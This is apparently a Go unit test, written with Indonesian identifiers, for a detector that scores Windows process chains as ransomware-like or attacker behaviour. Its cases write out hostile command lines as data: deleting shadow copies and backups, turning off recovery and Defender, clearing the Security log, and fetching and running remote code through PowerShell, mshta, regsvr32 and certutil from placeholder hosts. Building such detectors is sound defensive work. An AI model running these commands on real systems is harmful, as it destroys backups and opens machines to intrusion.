package mesin

import (
	"encoding/base64"
	"strings"
	"testing"
	"unicode/utf16"
)

func sandiPS(s string) string {
	var b []byte
	for _, c := range utf16.Encode([]rune(s)) {
		b = append(b, byte(c), byte(c>>8))
	}
	return base64.StdEncoding.EncodeToString(b)
}

func TestNilaiPerilaku(t *testing.T) {
	win := func(nama, cmd string) Langkah {
		return Langkah{Nama: nama, Jalur: `C:\Windows\System32\` + nama, Perintah: cmd, Windows: true}
	}
	lain := func(nama string) Langkah {
		return Langkah{Nama: nama, Jalur: `C:\Users\Budi\` + nama, Perintah: nama}
	}
	exp := win("explorer.exe", "explorer.exe")
	kasus := []struct {
		kode   string // kosong = biasa saja
		kuat   bool
		pelaku int
		r      []Langkah
	}{
		{"HapusCadangan", true, 1, []Langkah{win("cmd.exe", `cmd.exe /c vssadmin.exe Delete Shadows /All /Quiet`), lain("virus.exe"), exp}},
		{"HapusCadangan", true, 2, []Langkah{win("vssadmin.exe", `vssadmin  delete  shadows /all`), win("cmd.exe", ""), lain("virus.exe")}},
		{"HapusCadangan", true, 0, []Langkah{win("cmd.exe", `cmd /c v^s^s^admin d"e"lete shadows /all`), exp}},
		{"HapusCadangan", true, 1, []Langkah{win("wmic.exe", `wmic shadowcopy delete`), lain("virus.exe")}},
		{"HapusCadangan", true, 1, []Langkah{win("wbadmin.exe", `wbadmin delete catalog -quiet`), lain("virus.exe")}},
		{"HapusCadangan", true, 0, []Langkah{win("powershell.exe", `powershell -enc `+sandiPS(`Get-WmiObject Win32_Shadowcopy | ForEach-Object {$_.Delete();}`))}},
		{"MatikanPemulihan", true, 1, []Langkah{win("bcdedit.exe", `bcdedit /set {default} recoveryenabled No`), lain("virus.exe")}},
		{"MatikanPelindung", true, 0, []Langkah{win("powershell.exe", `powershell Set-MpPreference -DisableRealtimeMonitoring $true`)}},
		{"MatikanPelindung", true, 0, []Langkah{win("sc.exe", `sc stop WinDefend`)}},
		{"DokumenMenjalankanSkrip", true, 0, []Langkah{win("powershell.exe", `powershell -w hidden`), lain("WINWORD.EXE"), exp}},
		{"DokumenMenjalankanSkrip", true, 0, []Langkah{win("cmd.exe", `cmd /c x.bat`), lain("excel.exe")}},
		{"CelahOffice", true, 0, []Langkah{lain("apa.exe"), lain("EQNEDT32.EXE")}},
		{"UnduhJalankan", true, 0, []Langkah{win("powershell.exe", `powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://x/a')"`), exp}},
		{"UnduhJalankan", true, 0, []Langkah{win("powershell.exe", `powershell -EncodedCommand `+sandiPS(`IEX(iwr http://x/a)`)), exp}},
		{"UnduhJalankan", false, 0, []Langkah{win("powershell.exe", `powershell -c "irm https://contoh.id/pasang.ps1 | iex"`), exp}},
		{"SkripBerantai", true, 0, []Langkah{win("powershell.exe", `powershell -WindowStyle Hidden -File a.ps1`), win("wscript.exe", `wscript a.js`), exp}},
		{"MshtaJarakJauh", true, 0, []Langkah{win("mshta.exe", `mshta https://x/a.hta`), exp}},
		{"Regsvr32JarakJauh", true, 0, []Langkah{win("regsvr32.exe", `regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll`), exp}},
		{"UnduhLewatAlatWindows", false, 1, []Langkah{win("certutil.exe", `certutil -urlcache -split -f http://x/a.exe`), lain("virus.exe")}},
		{"HapusJejak", false, 0, []Langkah{win("wevtutil.exe", `wevtutil cl Security`)}},
		{"MeniruWindows", true, 0, []Langkah{lain("svchost.exe"), exp}},

		{"", false, 0, nil},
		{"", false, 0, []Langkah{win("svchost.exe", `svchost.exe -k netsvcs`)}},
		{"", false, 0, []Langkah{{Nama: "svchost.exe"}}}, // jalurnya tidak terbaca
		{"", false, 0, []Langkah{win("vssadmin.exe", `vssadmin list shadows`), lain("a.exe")}},
		{"", false, 0, []Langkah{win("vssadmin.exe", `vssadmin delete shadows /for=C: /oldest`), lain("a.exe")}},
		{"", false, 0, []Langkah{win("wbadmin.exe", `wbadmin delete backup -keepVersions:3`), lain("a.exe")}},
		{"", false, 0, []Langkah{win("bcdedit.exe", `bcdedit /set {default} recoveryenabled Yes`)}},
		{"", false, 0, []Langkah{win("bcdedit.exe", `bcdedit /enum`)}},
		{"", false, 0, []Langkah{win("powershell.exe", `powershell -ExecutionPolicy Bypass -NoProfile -File C:\kerja\cadangan.ps1`), exp}},
		{"", false, 0, []Langkah{win("powershell.exe", `powershell -NonInteractive -EncodedCommand `+sandiPS(`Get-Service | Out-String`)), lain("agen.exe")}},
		{"", false, 0, []Langkah{win("powershell.exe", `powershell -c "Invoke-WebRequest https://x/a.zip -OutFile a.zip"`), exp}},
		{"", false, 0, []Langkah{win("powershell.exe", `powershell Set-MpPreference -DisableRealtimeMonitoring $false`)}},
		{"", false, 0, []Langkah{win("sc.exe", `sc query WinDefend`)}},
		{"", false, 0, []Langkah{win("net.exe", `net stop spooler`)}},
		{"", false, 0, []Langkah{win("splwow64.exe", `splwow64`), lain("winword.exe")}},
		{"", false, 0, []Langkah{win("mshta.exe", `mshta C:\aplikasi\menu.hta`)}},
		{"", false, 0, []Langkah{win("regsvr32.exe", `regsvr32 /s C:\aplikasi\a.dll`)}},
		{"", false, 0, []Langkah{win("certutil.exe", `certutil -hashfile a.exe SHA256`)}},
		{"", false, 0, []Langkah{lain("game.exe"), exp}},
	}
	for _, k := range kasus {
		n := NilaiPerilaku(k.r)
		if n == nil {
			if k.kode != "" {
				t.Errorf("terlewat, mau %s: %+v", k.kode, k.r)
			}
			continue
		}
		if strings.TrimPrefix(n.Kode, "Perilaku.") != k.kode || n.Kuat != k.kuat || n.Pelaku != k.pelaku {
			t.Errorf("dapat %+v, mau %s kuat %v pelaku %d: %+v", *n, k.kode, k.kuat, k.pelaku, k.r[0])
		}
	}
	for _, s := range []string{"powershell -e " + strings.Repeat("İ", 40), "powershell -enc AAAAAAAAAAAAAAAAA", "powershell -enc İİİİ AAAAAAAAAAAAAAAAAAAAAAAA"} {
		NilaiPerilaku([]Langkah{win("powershell.exe", s)}) // tidak boleh panik
	}
}
